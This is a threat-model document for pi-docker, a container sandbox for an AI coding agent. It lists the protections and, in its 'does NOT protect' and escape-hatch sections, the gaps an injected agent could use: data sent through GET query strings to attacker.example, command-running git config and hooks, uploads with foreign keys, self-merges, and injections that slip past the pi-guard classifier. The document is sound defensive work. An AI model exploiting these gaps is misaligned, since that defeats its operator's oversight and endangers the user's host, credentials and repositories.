# Threat model

`pi-docker` assumes that the agent may misbehave, through prompt injection
from a file, a web page or a dependency, or through a plain mistake. It limits
the damage to the project you started it in.

## What the container protects

| Asset | How |
|---|---|
| Files outside the project | Only the current directory and `~/.pi-docker` are mounted. Running in `/`, your home directory, a folder above it, or a folder that holds or lies in credentials or pi-docker's own files is refused. Mount sources have their symlinks resolved before they are checked, and the agent cannot plant a symlink that a later session mounts. |
| Host credentials | `~/.ssh`, `~/.aws`, `~/.gitconfig`, keychains, cloud CLIs and the Docker socket are never mounted. Host variables only pass with `--env`. |
| Host pi config | The host `~/.pi` and `~/.agents` are never mounted, and neither is a folder that holds or lies in a file or folder they link to, such as extensions or skills kept in a notes repository. So the agent cannot plant extensions, `AGENTS.md` instructions or settings that an unsandboxed pi later loads. |
| Other projects | A session sees only its own project's sessions. Changes to the shared `~/.pi-docker/agent` that later sessions would load (extensions, skills, prompts, themes, packages, `AGENTS.md`, `SYSTEM.md`, `models.json`, settings other than display and model choices, logins) are reviewed when a session starts and ends, and undone unless you keep them. |
| The image | Read-only root filesystem. pi is installed as root and owned by root. Nothing the agent installs survives the run. |
| Privilege escalation | Unprivileged user, all capabilities dropped, `no-new-privileges`, no setuid binaries, no `sudo`. |
| Host resources | Memory, process and optional CPU limits. tmpfs mounts are size-limited. |
| Git metadata | `.git/hooks` is read-only, and `.git` is a mount point of its own, so it cannot be renamed or replaced. A `.git` file of a worktree or submodule is read-only. `.git/config` is writable, so git can pull, push and add remotes; it is checked when a session starts and ends against a list of keys known not to run code. Other keys and remote URLs with a helper (`ext::`) are removed, unless you keep them, after the config is copied to the quarantine folder. Everything else git would read config or hooks from (a `commondir`, submodules in `.git/modules`, worktrees, nested repositories) is checked too; hooks, links, redirects and config keys that run commands are moved to the quarantine folder unless you keep them. `--strict-git` keeps `.git/config` read-only as well. |
| Network exposure | No ports are published, except the OAuth callback ports during `--login`, and then only on `127.0.0.1`. |
| Uploads to arbitrary hosts | Levels 1, 2 and 3: pi sits on an internal network without a route out, and a proxy per session is its only way out. Level 1 lets only the provider hosts and `--allow` hosts through; levels 2 and 3 let any public host be read but only those hosts take data. External names do not resolve inside the container, so DNS cannot carry data out directly. The smoke test checks this for Docker; check it with `tests/smoke.sh` before you rely on it with another engine, such as Podman. |
| Uploads to the provider with foreign keys | Level 2 (default): requests to provider hosts must carry your own credentials, learned from pi's login and `--env` at the start and from refreshes of your own token. Repeated keys, keys in the body and uploads without a key are refused, and cookies are removed. Login hosts take nothing but a refresh of your own token, so the agent can neither upload to them nor make the proxy learn an attacker's token. |
| Known secrets and personal data | Levels 2 and 3: keys, private keys, JWTs, IBANs, card numbers, e-mail addresses, phone numbers and IP addresses are masked in every request before it leaves. Your own credentials in their headers and token refreshes to login hosts stay as they are, because they must reach their host. |
| Uploads to web hosts | Levels 2 and 3 (default is 2): the web is read-only. Only `GET` and `HEAD` without a body or trailers reach hosts that are not on your list; WebSockets, URLs over 1024 characters and headers over 4 KiB are refused, and a session may send at most 512 KiB in URLs and headers to such hosts. Bodies the proxy cannot decode are refused, and so is every request the proxy fails to check. Sending data needs a host in `~/.config/pi-docker/allow.txt` or `--allow HOST`. The file stays on your machine and is mounted read-only into the proxy, so the agent cannot edit it. |
| Forge tokens | Levels 2 and 3: the token in `forges.toml` is read by the proxy only. The agent gets a placeholder; the proxy replaces whatever `Authorization` header and cookies the agent sends, so the agent cannot read the token or use another one. |
| What the agent does on a forge | Levels 2 and 3: only for the repositories in `forges.toml`, over HTTPS. Git: fetch, and push of branches; tags, other refs and the `protected` branches (default `main`, `master`) are refused, and so is deleting a branch unless `allow_delete = true`, and a push the proxy cannot parse is refused. API: read the repository, and create or edit issues, pull requests, comments and labels. Merging (only with `allow_merge = true`), deleting a branch through the API (only with `allow_delete = true`, never a protected one), approving a review, settings, hooks, keys, secrets and everything not on the list are refused. Other repositories on the same host get no token and are read-only like the web. |
| Your network | Levels 2 and 3: the web is the public internet. Web hosts that resolve to private, loopback, link-local or shared addresses (your LAN, the host, cloud metadata) are refused, and the proxy connects to the address it checked. Level 1 reaches only the allowed hosts. |
| Prompt injections in web pages | Level 3: pi-guard, a local classifier, reads every web response that is text before the agent does, whatever its content type, including comments, prose attributes, strings in scripts and JSON. Flagged pages are blocked without repeating the injection to the agent; you see the sentence when the session ends. Pages longer than what pi-guard reads are cut. `--trust HOST` skips a host. |

## What the container does NOT protect

**The project directory.** The agent can read, change and delete every file
in it. Use git and review the diff before you trust the result.

**Code in the project that the host runs later.** The agent can edit anything
your tools execute: `Makefile`, `package.json` scripts, `.envrc` (direnv),
`.vscode/tasks.json`, `pyproject.toml` build hooks, test files, CI workflows,
pre-commit configs. When you run `make`, `npm install` or open the folder in an
IDE that trusts it, that code runs **on your host without a sandbox**. Review
changes to such files before you run them on the host. Better still, run them
in the container (`pi-docker --shell`).

**Git metadata while a session runs.** The check runs when a session starts
and when it ends. In between, the agent can write a `commondir`, a nested
repository with a hook, or a config key that runs a command (`.git/config` is
writable, unless you use `--strict-git`), and git on your host runs it if it
reads the project before the session ends, for example a shell prompt in another terminal or an
editor that shows git status. Do not run git in a project from the host while
pi works in it, or start pi-docker in a fresh clone.

**What allowed hosts receive.** Level 1 does not look into the traffic. Anything the agent
sends to an allowed host goes through, including uploads to the model
provider with an API key the agent chose, such as an attacker's key from a
prompt injection. Level 2 stops foreign keys at the provider, but anything
the agent sends with your own credentials reaches your account, and every
`--allow` host and every host in the allow file gets whatever the agent
sends, masked. Allow narrow, and only for the task. Level 0
(`--open-network`) and `--login` runs have full outbound network access,
your network included.

**Merging.** With `allow_merge = true` the agent opens a pull request and
merges it itself, so the only thing between its changes and `main` is the
forge's branch protection: required reviews, required status checks and
restricted merge rights apply to the bot user. Without them, a prompt
injection can bring code into `main` unreviewed. Pushes to `protected`
branches stay refused either way; the merge happens on the forge.

**What a forge token can do.** The proxy limits requests, but the token is
yours. GitHub's GraphQL names repositories by id, so the proxy cannot tie a
mutation to a listed repository; it only allows a short list of them
(`createPullRequest`, `createIssue`, `addComment` and a few more). Use a
token that is limited to the listed repositories and to issues, pull
requests and contents, ideally of a bot user. A force push cannot be seen in
a push request: turn on branch protection on the forge. Everything the agent
pushes or writes there is visible to everyone who can read the repository, so
list only private repositories you trust, or public ones you would publish
anyway. Pushed content is not masked (it is a compressed pack); text sent
through the API is. A push of `.github/workflows` or a CI file can run code
on the forge with the repository's secrets: require review on the forge, and
treat the pull request like any change the agent made. The forge host may be
on your network: the proxy connects to it although it is not public, but only
for the listed repositories. Requests for other repositories on that host are
read-only without a token, like any web host, and reach a private address
only because the host is a forge.

**Reads can carry data.** The web is read-only, but a `GET` still sends its
URL. An injected agent can fetch `https://attacker.example/?q=<text>`, and the
attacker reads the query, and the host name of a read reaches the attacker's
name server. Known secret formats are masked in URLs, and each URL is limited
to 1024 characters and each session to 512 KiB of URLs and headers, but
other text within these limits goes through. For a project where this
matters, use level 1, which allows no web at all.

**pi-guard is a classifier.** It misses injections that read like ordinary
text, and text hidden in markup it does not read, such as a tag name or a
short attribute. It reads at most 16 windows of 510 tokens and cuts the rest
of a page. Content that does not come from the web, such as a README in the
project or a dependency, is never scanned.

**Refusals name the host.** When pi tries to send data to a host that is not
allowed, the refusal tells pi how you can allow it, and pi passes that on.
An injected agent does the same for the attacker's host. Allow a host only
when you know why pi needs it.

**Masking is pattern matching.** It finds the listed formats. A password in
prose, a key split across lines, an encoded value or your source code itself
are not masked.

**Logins you accept.** Level 2 trusts the credentials in
`~/.pi-docker/agent/auth.json` that you accepted: the ones there at the first
session, the ones `pi-docker --login` makes, the ones you keep when asked,
and the tokens of refreshes the proxy saw. The agent can write the file, but
a key it plants is reported and stays untrusted unless you keep it. Answer
no unless you added the login yourself.

**Changes during a session.** The state folder is reviewed when a session
starts and ends. A second session that starts while the first one runs
reviews what the first agent changed until then.

**The session CA.** Level 2 decrypts all traffic of the agent. The CA key
stays in the proxy container and a temporary directory on your host, and is
deleted when the session ends.

**Your pi credentials.** The agent can read `~/.pi/agent/auth.json` inside the
container; pi needs it. Use a login or an API key you can revoke, and revoke
it if you suspect misuse.

**Variables passed with `--env`.** Anything you pass in, the agent can read.

**Sharing commands.** `/share` uploads the whole session and `/bug` uploads a
report. Sessions can contain file contents and secrets that appeared in the
conversation. Review them before you share. See the privacy section of the
README for the requests pi makes on its own.

**Paths shared with `--mount-ro`.** They are read-only, but the agent can read
and upload them.

**The container runtime.** A kernel or runtime bug can break any container.
Docker Desktop, OrbStack, Colima and Podman machine on macOS and Windows add a
virtual machine as a second boundary. On Linux, keep the kernel and the
runtime patched. Rootless Podman adds a user namespace.

**Malicious packages.** pi packages and extensions you install run inside the
container with the same rights as the agent.

## Escape hatches

| Option | Risk |
|---|---|
| `.git/config` writable (default) | Until the session ends, the config can hold a key that runs a command on your host. Do not run git in the project on the host meanwhile, or use `--strict-git`. |
| `--unsafe-git` | The agent can install git hooks and config that run on your host, and nothing checks for them. |
| `--open-network`, `--level 0` | The agent can reach and upload to any host. |
| `--allow HOST` | The agent can send data to `HOST`. |
| `mounts.txt` | Every listed path is readable by the agent, and so by your model provider. |
| `--mount-rw-unsafe`, `rw!` in `mounts.txt` | Like `--mount-rw`, but the checks for protected paths and git repositories are skipped. The agent can plant extensions, skills or git hooks that run on your host later. Use only for folders you review yourself. |
| `rw` in `mounts.txt`, `--mount-rw` | The agent can change those files. Anything your unsandboxed tools later read from them, notes included, can carry an injection into those sessions. Commits stay on you: folders that hold a git repository are never mounted writable. |
| `allow_delete = true` | The agent can delete any branch that is not protected, including branches of others and sources of open pull requests. Protected branches, tags and repositories stay out of reach; restore a deleted branch from a clone or the forge. |
| `allow_merge = true` | The agent can merge its own pull requests. Review depends on the forge's branch protection. |
| `forges.toml` | The agent can use every listed repository with the token's rights, within the rules above. A forge may name its own port; the proxy opens only that port, only for that host. List as few repositories as possible; `OWNER/*` lists every repository of that owner, so the token's scope is then the only limit inside it. |
| `--env NAME` | The agent can read the value. |
| `--trust HOST` | pi-guard does not read the pages of `HOST`. |
| `y` when pi-docker asks to keep changes | The git metadata or the state folder keeps what changed, and later sessions or git on your host use it. Answer `y` only for changes you made yourself. |
| `--mount-ro PATH` | The agent can read and upload the path. |
| `PI_DOCKER_HOME=~/.pi` | The agent can change your host pi config. Never do this. |
| `PI_DOCKER_USER=0:0` | pi has root rights in the container. Only for rootless engines. |
